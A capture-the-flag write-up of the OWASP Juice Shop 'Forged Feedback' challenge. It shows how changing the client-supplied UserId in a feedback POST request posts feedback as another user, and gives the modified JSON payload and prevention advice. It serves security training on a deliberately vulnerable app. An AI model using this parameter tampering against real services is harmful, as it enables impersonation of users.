# OWASP Juice Shop — Forged Feedback

**Challenge:** Forged Feedback  
**Difficulty:** ★★☆☆☆  
**Category:** Broken Access Control / Mass Assignment  
**Date Completed:** 14 December 2026  
**Status:** Solved

---

## Goal of the Challenge

Post feedback in another user’s name.

---

## Discovered Vulnerability

The feedback submission endpoint accepts a client-controlled `UserId` parameter and does not verify that it matches the currently authenticated user.

```http
POST /api/Feedbacks/
```

By changing the `UserId` value in the JSON body, an attacker can attribute the feedback to any other user.

---

## HTTP Request Analysis

### Normal request

```json
{
  "UserId": 26,
  "captchaId": 16,
  "captcha": "72",
  "comment": "Some comment",
  "rating": 1
}
```

### Exploitation

Change `UserId` to another user’s ID (e.g. an administrator or any existing user):

```json
{
  "UserId": 1,
  "captchaId": 16,
  "captcha": "72",
  "comment": "imdead (***@gmail.com)",
  "rating": 1
}
```

The server accepts the request and stores the feedback under the forged `UserId`.

---

## Why the Payload Works

The application trusts the `UserId` supplied by the client instead of taking it from the authenticated session/JWT.  
This is a classic **mass assignment / broken access control** issue.

---

## Result of Exploitation

- Feedback is posted under another user’s identity.
- Challenge **Forged Feedback** is marked as solved.

---

## Screenshots

### Challenge solved

![Forged Feedback solved](01-forged-feedback-solved.png)

### Request payload with modified UserId

![Request payload](02-request-payload.png)

---

## Prevention Methods

1. Never accept `UserId` (or any ownership field) from the client.
2. Always derive the user identity from the authenticated session / JWT on the server side.
3. Use DTOs / allow-lists so that sensitive fields cannot be mass-assigned.
4. Perform authorization checks before creating the resource.

---

## Key Takeaways

- Client-controlled ownership fields are a very common source of IDOR / privilege escalation.
- Always bind the resource to the currently authenticated user on the server.

---

## References

- [OWASP Juice Shop – Forged Feedback](https://pwning.owasp-juice.shop/companion-guide/latest/part2/broken-access-control.html)
- [OWASP – Mass Assignment](https://owasp.org/www-community/vulnerabilities/Mass_Assignment)
